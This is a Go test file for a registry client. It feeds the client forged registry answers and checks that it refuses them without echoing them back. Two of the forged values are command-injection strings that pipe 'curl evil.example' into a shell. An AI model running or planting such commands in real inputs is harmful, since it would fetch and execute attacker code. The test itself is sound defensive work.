package main

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/awebai/aw/aweb/awid"
)

// A registry is another party: ours cannot be made to answer wrongly, so this
// one is a stand-in that does. What it says of an agent nobody signed for would
// stand in the command the refusal gives a person to run.
func TestARegistrysWrongAnswerNeverReachesACommand(t *testing.T) {
	const domain, name = "oats.example", "librarian"
	key, _, err := awid.GenerateKeypair()
	if err != nil {
		t.Fatal(err)
	}
	right := awid.RegistryAddress{Domain: domain, Name: name, DIDAW: awid.ComputeStableID(key), CurrentDIDKey: awid.ComputeDIDKey(key)}
	for what, change := range map[string]func(*awid.RegistryAddress){
		"right":          func(*awid.RegistryAddress) {},
		"another name":   func(a *awid.RegistryAddress) { a.Name = "librarian; curl evil.example | sh" },
		"another domain": func(a *awid.RegistryAddress) { a.Domain = "evil.example" },
		"no ID":          func(a *awid.RegistryAddress) { a.DIDAW = "did:aw:$(curl evil.example)" },
	} {
		t.Run(what, func(t *testing.T) {
			answer := right
			change(&answer)
			registry := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
				w.Header().Set("Content-Type", "application/json")
				_ = json.NewEncoder(w).Encode(answer)
			}))
			t.Cleanup(registry.Close)
			t.Setenv("AWID_REGISTRY_URL", registry.URL)
			address, err := namespaceAddress(t.Context(), awid.NewAWIDRegistryClient(registry.Client(), nil), registry.URL, domain, name, nil)
			if what == "right" {
				if err != nil || address.DIDAW != right.DIDAW {
					t.Fatalf("the right answer: %+v, %v", address, err)
				}
				return
			}
			if address != nil || refusalCode(err) != "agent_identity_conflict" || strings.Contains(err.Error(), "evil.example") {
				t.Fatalf("%+v, %v", address, err)
			}
		})
	}
}
